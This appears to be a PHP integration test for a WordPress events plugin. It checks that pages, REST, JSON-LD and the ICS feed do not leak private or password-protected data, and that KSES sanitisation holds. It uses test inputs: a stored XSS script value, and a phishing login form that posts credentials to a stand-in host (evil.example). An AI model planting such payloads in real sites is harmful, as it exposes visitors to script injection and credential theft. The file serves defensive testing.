<?php
/**
 * Front-end output contract (final verification of the 2026-10-06 remediation):
 * what the public pages, calendar views, JSON-LD, REST API and .ics feed may
 * print, through real HTTP requests on Twenty Twenty-One (a classic theme whose
 * excerpt_more filter appends a "Continue reading" link) and in-process where
 * the behaviour is not request-bound.
 *
 *   - Excerpts are the plugin's own plain text, never the theme's excerpt
 *     (no "Continue reading" markup, no protected-post boilerplate).
 *   - Plain-text outputs (ICS) decode entities.
 *   - Out-of-range calendar cursors (year 9999) never fatal.
 *   - Related venues/organizers/series appear only when published; a
 *     password-protected one shows its name only.
 *   - Password-protected venue/organizer/series pages show the password form,
 *     and protected events keep their details out of REST and ICS.
 *   - The toolbar's KSES allowance never applies while content is saved.
 *   - Rich-text (wysiwyg) fields run shortcodes; the page's own calendar keeps
 *     its toolbar in every view; pagination recovers from a page past the end.
 *
 * Needs the disposable site's HTTP server at home_url() (harness README):
 *
 *   SKM_IT_DB=skm_it_x serve.sh <port>      (background)
 *   SKM_IT_DB=skm_it_x wp eval-file wp-content/plugins/skm-events/tests/front-fixes-test.php
 *
 * Seeds its own "FX" fixtures natively (FieldStore, no ACF), switches to
 * Twenty Twenty-One for the run, and removes everything it made at the end.
 */

require __DIR__ . '/support/wp-test.php';

use SkmEvents\Events\Cache;
use SkmEvents\Events\EventSync;
use SkmEvents\Fields\FieldStore;
use SkmEvents\Frontend\Calendar;
use SkmEvents\Frontend\Shortcodes;

$t = new SkmTest\Checks();
echo 'ACF active: ' . ( function_exists( 'get_field' ) ? 'yes' : 'no' ) . PHP_EOL;

if ( is_wp_error( wp_remote_get( home_url( '/' ), [ 'timeout' => 30 ] ) ) ) {
	fwrite( STDERR, 'The site HTTP server is not reachable at ' . home_url( '/' ) . "\n" );
	exit( 1 );
}

$made       = [];
$terms      = [];
$users      = [];
$orig_theme = get_stylesheet();
$orig_opts  = [];
foreach ( [ 'events_archive_page', 'events_per_page' ] as $o ) {
	$orig_opts[ $o ] = FieldStore::has_option( $o ) ? FieldStore::get_option( $o ) : null;
}

$post = static function ( string $type, string $title, array $extra = [] ) use ( &$made ): int {
	$id     = (int) wp_insert_post( $extra + [ 'post_type' => $type, 'post_status' => 'publish', 'post_title' => $title ] );
	$made[] = $id;
	return $id;
};
$fields = static function ( int $id, array $values ): void {
	foreach ( $values as $k => $v ) {
		FieldStore::set( $id, $k, $v );
	}
};
$day = static fn( int $n, string $time = '18:00:00' ): string => ( new DateTimeImmutable( 'now', wp_timezone() ) )->modify( "+$n days" )->format( 'Y-m-d' ) . ' ' . $time;
$event = static function ( string $title, array $values, array $extra = [] ) use ( $post, $fields ): int {
	$id = $post( 'skm_event', $title, $extra + [ 'post_content' => '<p>Body of ' . $title . '.</p>' ] );
	$fields( $id, $values + [ 'event_status' => 'scheduled' ] );
	EventSync::reindex( $id );
	return $id;
};
$get = static function ( string $url, int $redirects = 5 ): array {
	$r = wp_remote_get( $url, [ 'timeout' => 60, 'redirection' => $redirects ] );
	if ( is_wp_error( $r ) ) {
		return [ 'code' => 0, 'body' => '', 'location' => '', 'type' => '' ];
	}
	return [
		'code'     => (int) wp_remote_retrieve_response_code( $r ),
		'body'     => (string) wp_remote_retrieve_body( $r ),
		'location' => (string) wp_remote_retrieve_header( $r, 'location' ),
		'type'     => (string) wp_remote_retrieve_header( $r, 'content-type' ),
	];
};
$jsonld = static function ( string $html ): array {
	preg_match( '#<script type="application/ld\+json">(.*?)</script>#s', $html, $m );
	return (array) json_decode( $m[1] ?? '', true );
};
$roots = static fn( string $html ): int => (int) preg_match_all( '/class="skm-events-root[" ]/', $html );

// ------------------------------------------------------------------ fixtures
switch_theme( 'twentytwentyone' ); // its excerpt_more appends a "Continue reading" link

$cat = wp_insert_term( 'FX Talks', 'skm_event_category', [ 'slug' => 'fx-talks' ] );
$terms[] = [ (int) $cat['term_id'], 'skm_event_category' ];

$venue_pub  = $post( 'skm_event_venue', 'FX Public Hall' );
$fields( $venue_pub, [ 'address_1' => '1 FX Street', 'city' => 'FX City', 'lat' => '40.7', 'lng' => '-74.0' ] );
$venue_priv = $post( 'skm_event_venue', 'FXSECRET Hideout', [ 'post_status' => 'private' ] );
$fields( $venue_priv, [ 'address_1' => '1 HIDDENROAD', 'city' => 'Nowhere', 'lat' => '1.5', 'lng' => '2.5' ] );
$venue_pw   = $post( 'skm_event_venue', 'FX Locked Venue', [ 'post_password' => 'fxpw' ] );
$fields( $venue_pw, [ 'address_1' => 'PWADDRESS 9', 'phone' => '555-0100', 'email' => 'pwvenue-secret@example.com', 'accessibility_notes' => 'PWACCESSNOTE', 'lat' => '3.5', 'lng' => '4.5' ] );

$org_draft = $post( 'skm_event_organizer', 'FXDRAFTORG Name', [ 'post_status' => 'draft' ] );
$fields( $org_draft, [ 'email' => 'draftorg-secret@example.com' ] );
$org_pw    = $post( 'skm_event_organizer', 'FX Locked Org', [ 'post_password' => 'fxpw' ] );
$fields( $org_pw, [ 'description' => 'PWORGDESC', 'contact_name' => 'PWCONTACT', 'email' => 'pworg-secret@example.com' ] );
$org_rich  = $post( 'skm_event_organizer', 'FX Rich Org' );
$fields( $org_rich, [ 'description' => "We host talks.\n\n[caption id=\"\" align=\"alignnone\" width=\"40\"]<img src=\"" . includes_url( 'images/w-logo-blue.png' ) . "\" width=\"40\" height=\"40\" alt=\"\" /> FX org hall[/caption]" ] );

$series_draft = $post( 'skm_event_series', 'FXDRAFTSERIES', [ 'post_status' => 'draft' ] );
$series_pw    = $post( 'skm_event_series', 'FX Locked Series', [ 'post_password' => 'fxpw' ] );
$fields( $series_pw, [ 'series_description' => 'PWSERIESDESC', 'series_date_summary' => 'PWSUMMARY' ] );
$series_rich  = $post( 'skm_event_series', 'FX Rich Series' );
$fields( $series_rich, [ 'series_description' => "Join us every week -- don't miss it.\n\n[caption id=\"\" align=\"alignnone\" width=\"40\"]<img src=\"" . includes_url( 'images/w-logo-blue.png' ) . "\" width=\"40\" height=\"40\" alt=\"\" /> FX series hall[/caption]" ] );

$long = '<!-- wp:paragraph --><p>' . str_repeat( 'Lorem ipsum dolor sit amet consectetur. ', 15 ) . '[gallery ids="1"] It&#8217;s the end.</p><!-- /wp:paragraph -->';
$ev_rel    = $event( 'FX Relations Event', [ 'start_at' => $day( 5 ), 'venues' => [ $venue_priv, $venue_pub ], 'organizers' => [ $org_draft, $org_pw ], 'series' => $series_draft ], [ 'post_content' => $long ] );
wp_set_object_terms( $ev_rel, [ 'fx-talks' ], 'skm_event_category' );
$ev_pwven  = $event( 'FX Locked Venue Event', [ 'start_at' => $day( 6 ), 'venues' => [ $venue_pw ], 'organizers' => [ $org_pw ] ] );
$ev_locked = $event( 'FX Members Only', [ 'start_at' => $day( 7 ), 'virtual_mode' => 'virtual', 'public_video_url' => 'https://video.example/PWVIDEO', 'registration_url' => 'https://reg.example/PWREG', 'venues' => [ $venue_pub ] ], [ 'post_password' => 'fxpw', 'post_content' => '<p>PWBODY secret words.</p>' ] );
$ev_title  = $event( 'FX Rock & Roll -- Live', [ 'start_at' => $day( 8 ) ], [ 'post_content' => "<p>It's great &amp; fun.</p>" ] );
$ev_tokyo  = $event( 'FX Tokyo Midnight', [ 'start_at' => $day( 20, '00:30:00' ), 'end_at' => $day( 20, '01:30:00' ), 'timezone' => 'Asia/Tokyo' ] );
$ev_virt   = $event( 'FX Virtual Talk', [ 'start_at' => $day( 9 ), 'virtual_mode' => 'virtual', 'public_video_url' => 'https://video.example/fxlive', 'private_join_url' => 'https://join.example/SECRETJOIN' ] );
$ev_hybrid = $event( 'FX Hybrid Talk', [ 'start_at' => $day( 10 ), 'virtual_mode' => 'hybrid', 'public_video_url' => 'https://video.example/fxhybrid', 'venues' => [ $venue_pub ] ] );
$ev_feat   = $event( 'FX Featured', [ 'start_at' => $day( 11 ), 'featured' => 1 ] );
$ev_manual = $event( 'FX Manual Excerpt', [ 'start_at' => $day( 12 ) ], [ 'post_excerpt' => 'FX manual <b>excerpt</b> &amp; more' ] );
$ev_bad    = $event( 'FX Bad Status', [ 'start_at' => $day( 13 ), 'virtual_mode' => 'virtual' ] );
update_post_meta( $ev_bad, 'event_status', '"><script>alert(1)</script>' ); // as core add_meta writes it
update_post_meta( $ev_bad, 'virtual_provider', '<b>zoomx</b>' );
EventSync::reindex( $ev_bad );

$page_two   = $post( 'page', 'FX Two Calendars', [ 'post_content' => "[skm_events view=\"month\"]\n\n[skm_events view=\"list\"]" ] );
$page_photo = $post( 'page', 'FX Photo Embed', [ 'post_content' => '[skm_events view="photo"]' ] );
$page_arch  = $post( 'page', 'FX Archive Page', [ 'post_content' => '<p>FX intro.</p>' ] );
FieldStore::set_option( 'events_per_page', 100 );
Cache::flush_all();

$archive = (string) get_post_type_archive_link( 'skm_event' );
$all     = [ $ev_rel, $ev_pwven, $ev_locked, $ev_title, $ev_tokyo, $ev_virt, $ev_hybrid, $ev_feat, $ev_manual, $ev_bad ];
$secrets = [ 'FXSECRET', 'HIDDENROAD', 'FXDRAFTORG', 'draftorg-secret', 'FXDRAFTSERIES', 'PWADDRESS', 'pwvenue-secret', 'pworg-secret', 'PWORGDESC', 'PWCONTACT' ];
$leaks   = static fn( string $body ): array => array_values( array_filter( $secrets, static fn( string $s ): bool => str_contains( $body, $s ) ) );

try {
	// ------------------------------------------------ excerpts (F15)
	$t->section( 'Excerpts: the plugin\'s own plain text, never the theme\'s' );
	$list = $get( $archive )['body'];
	preg_match_all( '#<p class="skm-events__card-excerpt">(.*?)</p>#s', $list, $m );
	$cards = implode( "\n", $m[1] );
	$t->check( 'list cards: excerpts present', count( $m[1] ) >= 3, 'excerpts ' . count( $m[1] ) );
	$t->check( 'list cards: no theme "Continue reading" link, raw or escaped', ! str_contains( $cards, 'Continue reading' ) && ! str_contains( $cards, 'more-link' ) && ! str_contains( $cards, '&lt;a' ), substr( $cards, 0, 300 ) );
	// 15 x six words: trimmed to 55, so the ninth repetition's "Lorem" ends it.
	$t->check( 'list cards: shortcodes and block markup removed, long text trimmed to 55 words with an ellipsis', ! str_contains( $cards, '[gallery' ) && ! str_contains( $cards, 'wp:paragraph' ) && str_contains( $cards, str_repeat( 'Lorem ipsum dolor sit amet consectetur. ', 9 ) . 'Lorem…' ) );
	$t->check( 'list cards: manual excerpt as plain text', str_contains( $cards, 'FX manual excerpt &amp; more' ) );
	$t->check( 'list cards: a protected event shows no excerpt boilerplate', ! str_contains( $list, 'There is no excerpt' ) && ! str_contains( $list, 'PWBODY' ) );
	$photo = $get( add_query_arg( 'skm_view', 'photo', $archive ) )['body'];
	$t->check( 'photo cards: no "Continue reading"', str_contains( $photo, 'skm-events__card-excerpt' ) && ! str_contains( $photo, 'Continue reading' ) );

	$ld = $jsonld( $get( (string) get_permalink( $ev_rel ) )['body'] );
	$t->check( 'JSON-LD description: plain, no "Continue reading"', isset( $ld['description'] ) && ! str_contains( $ld['description'], 'Continue reading' ) && str_contains( $ld['description'], 'Lorem ipsum' ), (string) ( $ld['description'] ?? '(none)' ) );

	$rest = json_decode( $get( rest_url( 'skm-events/v1/events?per_page=100&limit=100' ) )['body'], true );
	$by   = [];
	foreach ( (array) $rest as $row ) {
		$by[ (int) ( $row['post_id'] ?? 0 ) ] = $row;
	}
	$t->check( 'REST list: excerpt plain, no "Continue reading"', isset( $by[ $ev_rel ] ) && ! str_contains( $by[ $ev_rel ]['excerpt'], 'Continue reading' ) && str_contains( $by[ $ev_rel ]['excerpt'], 'Lorem ipsum' ) && str_contains( $by[ $ev_title ]['excerpt'] ?? '', "It's great & fun." ), (string) ( $by[ $ev_title ]['excerpt'] ?? '' ) );
	$pv = json_decode( $get( rest_url( 'skm-events/v1/preview/' . $ev_rel ) )['body'], true );
	$t->check( 'REST preview: excerpt without "Continue reading"', is_array( $pv ) && ! str_contains( (string) ( $pv['excerpt'] ?? '' ), 'Continue reading' ) && str_contains( (string) ( $pv['excerpt'] ?? '' ), 'Lorem ipsum' ) );

	// In-process, any theme filter: excerpt_more and excerpt_length are ignored.
	add_filter( 'excerpt_more', $more = static fn(): string => '<a href="https://wrong.example/">FXMORE</a>', 999 );
	add_filter( 'excerpt_length', $len = static fn(): int => 3, 999 );
	$x = class_exists( 'SkmEvents\Frontend\Text' ) ? SkmEvents\Frontend\Text::excerpt( $ev_rel ) : '';
	$t->check( 'Text::excerpt ignores the theme\'s excerpt_more / excerpt_length', $x !== '' && ! str_contains( $x, 'FXMORE' ) && str_word_count( $x ) > 40, $x );
	$t->check( 'Text::excerpt: manual excerpt, decoded plain text; protected post gives ""', class_exists( 'SkmEvents\Frontend\Text' ) && SkmEvents\Frontend\Text::excerpt( $ev_manual ) === 'FX manual excerpt & more' && SkmEvents\Frontend\Text::excerpt( $ev_locked ) === '' );
	remove_filter( 'excerpt_more', $more, 999 );
	remove_filter( 'excerpt_length', $len, 999 );

	// ------------------------------------------------ ICS (F15, F19)
	$t->section( 'ICS feed' );
	$feed_url = home_url( '/skm-events.ics' );
	$r        = $get( $feed_url, 0 );
	$t->check( '/skm-events.ics answers 200 text/calendar itself (no redirect to a trailing slash)', $r['code'] === 200 && str_contains( $r['type'], 'text/calendar' ), "{$r['code']} {$r['location']}" );
	$ics    = $get( $feed_url )['body'];
	$events = [];
	foreach ( explode( 'BEGIN:VEVENT', $ics ) as $block ) {
		if ( preg_match( '/^SUMMARY:(.*)$/m', $block, $sm ) ) {
			$events[ trim( $sm[1] ) ] = $block;
		}
	}
	// Core prefixes a protected post's title ("Protected: FX Members Only").
	$fx = array_filter( $events, static fn( string $k ): bool => str_contains( $k, 'FX ' ), ARRAY_FILTER_USE_KEY );
	$members = (string) current( array_filter( $fx, static fn( string $k ): bool => str_contains( $k, 'FX Members Only' ), ARRAY_FILTER_USE_KEY ) );
	$t->check( 'ICS SUMMARY decoded: "FX Rock & Roll — Live"', isset( $events['FX Rock & Roll — Live'] ), implode( ' | ', array_keys( $fx ) ) );
	$t->check( 'ICS: no HTML entities in any FX SUMMARY/DESCRIPTION', ! preg_match( '/&#?\w+\\\\?;/', implode( '', array_keys( $fx ) ) . implode( '', array_map( static fn( string $b ): string => preg_match( '/^DESCRIPTION:(.*)$/m', $b, $d ) ? $d[1] : '', $fx ) ) ) );
	$t->check( 'ICS DESCRIPTION: no "Continue reading"', $fx !== [] && ! str_contains( implode( '', $fx ), 'Continue reading' ) && str_contains( $events['FX Relations Event'] ?? '', 'DESCRIPTION:Lorem ipsum' ) );
	$t->check( 'ICS: protected event has no DESCRIPTION', $members !== '' && ! str_contains( $members, 'DESCRIPTION' ) && ! str_contains( $ics, 'There is no excerpt' ) && ! str_contains( $ics, 'PWBODY' ) );
	$t->check( 'ICS: no private/draft related post leaks', $leaks( $ics ) === [], implode( ',', $leaks( $ics ) ) );

	// ------------------------------------------------ password-protected events in REST (F02/F03)
	$t->section( 'REST: protected events, statuses, relations' );
	$lk = $by[ $ev_locked ] ?? [];
	$t->check( 'protected event: no excerpt, video URL, registration URL, venues', $lk !== [] && $lk['excerpt'] === '' && $lk['virtual']['public_video_url'] === '' && $lk['registration_url'] === '' && $lk['venues'] === [] && ! str_contains( wp_json_encode( $lk ), 'PW' ), wp_json_encode( $lk ) );
	$single = json_decode( $get( rest_url( 'skm-events/v1/events/' . $ev_locked ) )['body'], true );
	$t->check( 'protected event (single route): same', is_array( $single ) && isset( $single[0] ) && ! str_contains( wp_json_encode( $single ), 'PWVIDEO' ) && ! str_contains( wp_json_encode( $single ), 'PWREG' ) );
	$t->check( 'unknown stored status/provider are not echoed', ( $by[ $ev_bad ]['status'] ?? '' ) === 'scheduled' && ( $by[ $ev_bad ]['virtual']['provider'] ?? '' ) === 'none', wp_json_encode( $by[ $ev_bad ] ?? [] ) );
	$rel = $by[ $ev_rel ] ?? [];
	$t->check( 'related posts: only the published venue; protected organizer by name only; draft series omitted',
		array_column( $rel['venues'] ?? [], 'id' ) === [ $venue_pub ] && array_column( $rel['organizers'] ?? [], 'id' ) === [ $org_pw ] && ( $rel['organizers'][0]['email'] ?? 'x' ) === '' && array_key_exists( 'series', $rel ) && $rel['series'] === null,
		wp_json_encode( [ $rel['venues'] ?? null, $rel['organizers'] ?? null, $rel['series'] ?? null ] ) );
	$pwv = $by[ $ev_pwven ] ?? [];
	$t->check( 'protected venue: name only (no address or coordinates)', str_contains( (string) ( $pwv['venues'][0]['name'] ?? '' ), 'FX Locked Venue' ) && $pwv['venues'][0]['address'] === '' && $pwv['venues'][0]['lat'] === null, wp_json_encode( $pwv['venues'] ?? null ) );
	$t->check( 'REST list: no private/draft/protected details anywhere', $leaks( wp_json_encode( $rest ) ) === [], implode( ',', $leaks( wp_json_encode( $rest ) ) ) );
	$bad = $get( rest_url( 'skm-events/v1/events?from=today' ) );
	$t->check( 'REST from=today: 400 naming the accepted format', $bad['code'] === 400 && str_contains( $bad['body'], 'YYYY-MM-DD' ), "{$bad['code']} {$bad['body']}" );

	// ------------------------------------------------ relations on pages (F01/F14)
	$t->section( 'Related posts on public pages' );
	$ev = $get( (string) get_permalink( $ev_rel ) )['body'];
	$t->check( 'event page: published venue shown, private/draft ones and protected details not', str_contains( $ev, 'FX Public Hall' ) && str_contains( $ev, 'FX Locked Org' ) && $leaks( $ev ) === [], implode( ',', $leaks( $ev ) ) );
	$t->check( 'event page JSON-LD: location is the published venue', ( $jsonld( $ev )['location']['name'] ?? '' ) === 'FX Public Hall' );
	$pv_page = $get( (string) get_permalink( $ev_pwven ) )['body'];
	$t->check( 'event with a protected venue: its name, not its address or contacts', str_contains( $pv_page, 'FX Locked Venue' ) && $leaks( $pv_page ) === [] && ! str_contains( wp_json_encode( $jsonld( $pv_page ) ), 'PWADDRESS' ), implode( ',', $leaks( $pv_page ) ) );
	foreach ( [ 'list' => $list, 'photo' => $photo, 'map' => $get( add_query_arg( 'skm_view', 'map', $archive ) )['body'] ] as $name => $body ) {
		$t->check( "$name view: no private/draft/protected related details", $leaks( $body ) === [] && str_contains( $body, 'FX Public Hall' ), implode( ',', $leaks( $body ) ) );
	}

	// ------------------------------------------------ password-protected place pages (F14)
	$t->section( 'Password-protected venue / organizer / series pages' );
	foreach ( [ 'venue' => [ $venue_pw, [ 'PWADDRESS', '555-0100', 'pwvenue-secret', 'PWACCESSNOTE' ] ], 'organizer' => [ $org_pw, [ 'PWORGDESC', 'PWCONTACT', 'pworg-secret' ] ], 'series' => [ $series_pw, [ 'PWSERIESDESC', 'PWSUMMARY' ] ] ] as $name => [ $id, $hidden ] ) {
		$b    = $get( (string) get_permalink( $id ) )['body'];
		$seen = array_filter( $hidden, static fn( string $s ): bool => str_contains( $b, $s ) );
		$t->check( "$name: password form, none of its fields", str_contains( $b, 'post-password-form' ) && $seen === [] && str_contains( $b, 'skm-events-single__title' ), implode( ',', $seen ) );
	}
	$pp = wp_remote_post( site_url( 'wp-login.php?action=postpass' ), [ 'body' => [ 'post_password' => 'fxpw' ], 'redirection' => 0 ] );
	$r  = wp_remote_get( (string) get_permalink( $venue_pw ), [ 'timeout' => 60, 'cookies' => is_wp_error( $pp ) ? [] : wp_remote_retrieve_cookies( $pp ) ] );
	$t->check( 'venue: fields shown once the password is entered', str_contains( (string) wp_remote_retrieve_body( $r ), 'PWADDRESS' ) );

	// Review R02: the REST and feed responses are public (the preview says
	// "Cache-Control: public"), so a visitor who entered the event's password
	// must get exactly what everyone gets — never protected text a shared cache
	// could hand to the next visitor.
	$t->section( 'Protected events: public responses do not depend on the password cookie (R02)' );
	$cookies = is_wp_error( $pp ) ? [] : wp_remote_retrieve_cookies( $pp );
	$with    = static fn( string $url ): array => (array) wp_remote_get( $url, [ 'timeout' => 60, 'cookies' => $cookies ] );
	$t->check( 'the password cookie is valid (the event page shows the protected body)', str_contains( (string) wp_remote_retrieve_body( $with( (string) get_permalink( $ev_locked ) ) ), 'PWBODY' ) );
	$pv_url = rest_url( 'skm-events/v1/preview/' . $ev_locked );
	$pv     = $with( $pv_url );
	$pv_j   = json_decode( (string) wp_remote_retrieve_body( $pv ), true );
	$t->check( 'preview with the cookie: no excerpt, no protected text', is_array( $pv_j ) && $pv_j['excerpt'] === '' && ! str_contains( (string) wp_remote_retrieve_body( $pv ), 'PWBODY' ), (string) wp_remote_retrieve_body( $pv ) );
	$t->check( 'preview with the cookie: identical to the anonymous response', wp_remote_retrieve_body( $pv ) === $get( $pv_url )['body'] );
	$t->check( 'preview: the final HTTP header is still the public 5-minute policy', str_contains( (string) wp_remote_retrieve_header( $pv, 'cache-control' ), 'public, max-age=300' ), (string) wp_remote_retrieve_header( $pv, 'cache-control' ) );
	$list_url = rest_url( 'skm-events/v1/events?per_page=100&limit=100' );
	$t->check( 'REST list with the cookie: identical to the anonymous response', (string) wp_remote_retrieve_body( $with( $list_url ) ) === $get( $list_url )['body'] && ! str_contains( (string) wp_remote_retrieve_body( $with( $list_url ) ), 'PWBODY' ) );
	$single_url = rest_url( 'skm-events/v1/events/' . $ev_locked );
	$t->check( 'REST single with the cookie: identical, no protected details', (string) wp_remote_retrieve_body( $with( $single_url ) ) === $get( $single_url )['body'] && ! str_contains( (string) wp_remote_retrieve_body( $with( $single_url ) ), 'PWVIDEO' ) );
	$t->check( 'feed with the cookie: no protected text', ! str_contains( (string) wp_remote_retrieve_body( $with( home_url( '/skm-events.ics' ) ) ), 'PWBODY' ) );
	$open_pv = $get( rest_url( 'skm-events/v1/preview/' . $ev_title ) );
	$open_hd = wp_remote_retrieve_header( wp_remote_get( rest_url( 'skm-events/v1/preview/' . $ev_title ), [ 'timeout' => 60 ] ), 'cache-control' );
	$t->check( 'an unprotected event keeps its preview text and the 5-minute public cache', ( json_decode( $open_pv['body'], true )['excerpt'] ?? '' ) !== '' && str_contains( (string) $open_hd, 'public, max-age=300' ), (string) $open_hd );

	// ------------------------------------------------ event page details
	$t->section( 'Event pages' );
	$tk = $get( (string) get_permalink( $ev_tokyo ) )['body'];
	preg_match( '#<div class="skm-events-single__when">(.*?)</div>#s', $tk, $w );
	$t->check( 'another-timezone event: time carries its zone (JST)', str_contains( $w[1] ?? '', 'JST' ), trim( wp_strip_all_tags( $w[1] ?? '' ) ) );
	$lp = $get( (string) get_permalink( $ev_locked ) )['body'];
	$t->check( 'protected event page: no registration link, no video URL', str_contains( $lp, 'post-password-form' ) && ! str_contains( $lp, 'PWREG' ) && ! str_contains( $lp, 'PWVIDEO' ) );
	$t->check( 'protected event: no registration link on its card', ! str_contains( $list, 'PWREG' ) );
	$vl = $jsonld( $get( (string) get_permalink( $ev_virt ) )['body'] );
	$t->check( 'virtual event JSON-LD: VirtualLocation with the public URL', ( $vl['location']['@type'] ?? '' ) === 'VirtualLocation' && ( $vl['location']['url'] ?? '' ) === 'https://video.example/fxlive' && ! str_contains( wp_json_encode( $vl ), 'SECRETJOIN' ), wp_json_encode( $vl['location'] ?? null ) );
	$hl  = $jsonld( $get( (string) get_permalink( $ev_hybrid ) )['body'] );
	$loc = $hl['location'] ?? [];
	$t->check( 'hybrid event JSON-LD: Place and VirtualLocation', is_array( $loc ) && array_column( $loc, '@type' ) === [ 'Place', 'VirtualLocation' ] && ( $loc[1]['url'] ?? '' ) === 'https://video.example/fxhybrid', wp_json_encode( $loc ) );
	$t->check( 'protected virtual event JSON-LD: no VirtualLocation', ! str_contains( wp_json_encode( $jsonld( $lp ) ), 'PWVIDEO' ) );

	// ------------------------------------------------ rich text (F01/F14 regression)
	$t->section( 'Rich-text fields' );
	$sr = $get( (string) get_permalink( $series_rich ) )['body'];
	$t->check( 'series description: shortcodes run, paragraphs and typography as before', str_contains( $sr, 'wp-caption' ) && ! str_contains( $sr, '[caption' ) && str_contains( $sr, '<p>Join us every week &#8212; don&#8217;t miss it.</p>' ), substr( (string) strstr( $sr, 'Join us' ), 0, 200 ) );
	$or = $get( (string) get_permalink( $org_rich ) )['body'];
	$t->check( 'organizer description: shortcodes run', str_contains( $or, 'wp-caption' ) && ! str_contains( $or, '[caption' ) && str_contains( $or, '<p>We host talks.</p>' ) );

	// ------------------------------------------------ calendars (F09, F15, F16)
	$t->section( 'Calendars' );
	foreach ( [ 'skm_view=week&skm_week=9999-12-28', 'skm_view=week&skm_week=9999-12-31', 'skm_view=month&skm_month=9999-12', 'skm_view=day&skm_day=9999-12-31', 'skm_view=week&skm_week=9998-12-28' ] as $q ) {
		$r = $get( $archive . '?' . $q );
		$t->check( "archive ?$q: 200 with the calendar", $r['code'] === 200 && $roots( $r['body'] ) === 1, "code {$r['code']}" );
	}
	$r = $get( (string) get_permalink( $page_two ) . '?skm2_view=week&skm2_week=9999-12-28' );
	$t->check( 'embed ?skm2_week=9999-12-28: 200 with both calendars', $r['code'] === 200 && $roots( $r['body'] ) === 2, "code {$r['code']}" );

	foreach ( [ 'photo', 'summary', 'map' ] as $v ) {
		$t->check( "archive ?skm_view=$v keeps the toolbar", str_contains( $get( add_query_arg( 'skm_view', $v, $archive ) )['body'], 'skm-events__switcher' ) );
	}
	$t->check( 'category archive ?skm_view=summary keeps the toolbar', str_contains( $get( add_query_arg( 'skm_view', 'summary', (string) get_term_link( (int) $cat['term_id'] ) ) )['body'], 'skm-events__switcher' ) );
	$t->check( 'shortcode photo view: no toolbar (unchanged)', ! str_contains( $get( (string) get_permalink( $page_photo ) )['body'], 'skm-events__switcher' ) );
	$t->check( 'first calendar keeps the search field id #skm-events-s', str_contains( $list, 'id="skm-events-s"' ) );
	// Behaviour (Back/Forward stays in place on a block theme) needs a browser;
	// this pins the cause: a pushed entry must keep core's wpInteractivityId.
	$t->check( 'in-place navigation keeps other scripts\' history state', (bool) preg_match( '/pushState\(\s*Object\.assign\(\s*\{\},\s*window\.history\.state,/', (string) file_get_contents( SKM_EVENTS_DIR . 'assets/js/skm-events.js' ) ) );

	$two = $get( (string) get_permalink( $page_two ) )['body'];
	preg_match_all( '/id="(skm-featured-[^"]*)"/', $two, $ids );
	$t->check( 'featured strip id follows its calendar\'s prefix (stable across in-place swaps)', $ids[1] === [ 'skm-featured-skm2' ] && str_contains( $two, 'aria-labelledby="skm-featured-skm2"' ), implode( ',', $ids[1] ) );

	FieldStore::set_option( 'events_per_page', 2 );
	Cache::flush_all();
	$r = $get( $archive . '?skm_page=999' )['body'];
	$t->check( 'page past the end: the last page is shown, with pagination', str_contains( $r, 'skm-events__pagination' ) && (bool) preg_match( '#aria-current="page" class="page-numbers current">(\d+)<#', $r, $cur ) && (int) $cur[1] > 1 && str_contains( $r, 'skm-events__card' ) && ! str_contains( $r, 'No upcoming events.' ) );
	FieldStore::set_option( 'events_per_page', 100 );
	Cache::flush_all();

	// ------------------------------------------------ archive page redirect (F17)
	FieldStore::set_option( 'events_archive_page', $page_arch );
	$r = $get( $archive, 0 );
	$t->check( 'post-type archive redirects to the archive page temporarily (302)', $r['code'] === 302 && str_starts_with( $r['location'], (string) get_permalink( $page_arch ) ), "{$r['code']} {$r['location']}" );
	FieldStore::delete_option( 'events_archive_page' );

	// ------------------------------------------------ KSES allowance (F15 security)
	$t->section( 'Toolbar KSES allowance' );
	$phish = '<form action="https://evil.example/collect" method="post"><input type="text" name="log"><input type="password" name="pwd"><button type="submit">Log in</button></form>';
	Calendar::reset();
	do_shortcode( '[skm_events]' );
	$k = wp_kses_post( $phish );
	$t->check( 'after a shortcode render, wp_kses_post outside the_content still strips <form>/<input>', ! str_contains( $k, '<input' ) && ! str_contains( $k, '<form' ), $k );

	$author  = (int) wp_insert_user( [ 'user_login' => 'fx_author_' . wp_generate_password( 6, false ), 'user_pass' => wp_generate_password(), 'user_email' => 'fx' . wp_generate_password( 6, false ) . '@example.com', 'role' => 'author' ] );
	$users[] = $author;
	$prev    = get_current_user_id();
	wp_set_current_user( $author );
	$a = $post( 'post', 'FX author A', [ 'post_author' => $author, 'post_status' => 'draft', 'post_content' => '[skm_events]' ] );
	$b = $post( 'post', 'FX author B', [ 'post_author' => $author, 'post_status' => 'draft', 'post_content' => 'b' ] );
	Shortcodes::$used = false;
	Calendar::reset();
	$req = new WP_REST_Request( 'POST', '/batch/v1' );
	$req->set_header( 'Content-Type', 'application/json' );
	$req->set_body( wp_json_encode( [ 'validation' => 'normal', 'requests' => [
		[ 'method' => 'POST', 'path' => "/wp/v2/posts/$a", 'body' => [ 'content' => '[skm_events]' ] ],
		[ 'method' => 'POST', 'path' => "/wp/v2/posts/$b", 'body' => [ 'content' => $phish ] ],
	] ] ) );
	$res    = rest_do_request( $req );
	$stored = (string) get_post_field( 'post_content', $b );
	$t->check( 'Author REST batch: shortcode rendered first, then the login form is still stripped on save', Shortcodes::$used && $res->get_status() === 207 && ! str_contains( $stored, '<input' ) && ! str_contains( $stored, '<form' ), "status {$res->get_status()} stored: $stored" );
	wp_set_current_user( $prev );

	// Front-end rendering through a strict content filter: the toolbar survives, a password field does not.
	$GLOBALS['post'] = get_post( $page_photo );
	setup_postdata( $GLOBALS['post'] );
	add_filter( 'the_content', 'wp_kses_post', 99 );
	Calendar::reset();
	$html = apply_filters( 'the_content', '[skm_events view="list"]' . $phish );
	remove_filter( 'the_content', 'wp_kses_post', 99 );
	wp_reset_postdata();
	$t->check( 'front end, kses on the_content: toolbar search/hidden/checkbox inputs survive', str_contains( $html, '<form class="skm-events__search"' ) && str_contains( $html, 'type="search"' ) && str_contains( $html, 'type="hidden"' ) && str_contains( $html, 'type="checkbox"' ) );
	$t->check( 'front end, kses on the_content: no password field', ! str_contains( $html, 'type="password"' ) );
} finally {
	switch_theme( $orig_theme );
	foreach ( $orig_opts as $o => $v ) {
		$v === null ? FieldStore::delete_option( $o ) : FieldStore::set_option( $o, $v );
	}
	foreach ( $made as $id ) {
		wp_delete_post( $id, true );
	}
	foreach ( $terms as [ $id, $tax ] ) {
		wp_delete_term( $id, $tax );
	}
	require_once ABSPATH . 'wp-admin/includes/user.php';
	foreach ( $users as $id ) {
		wp_delete_user( $id );
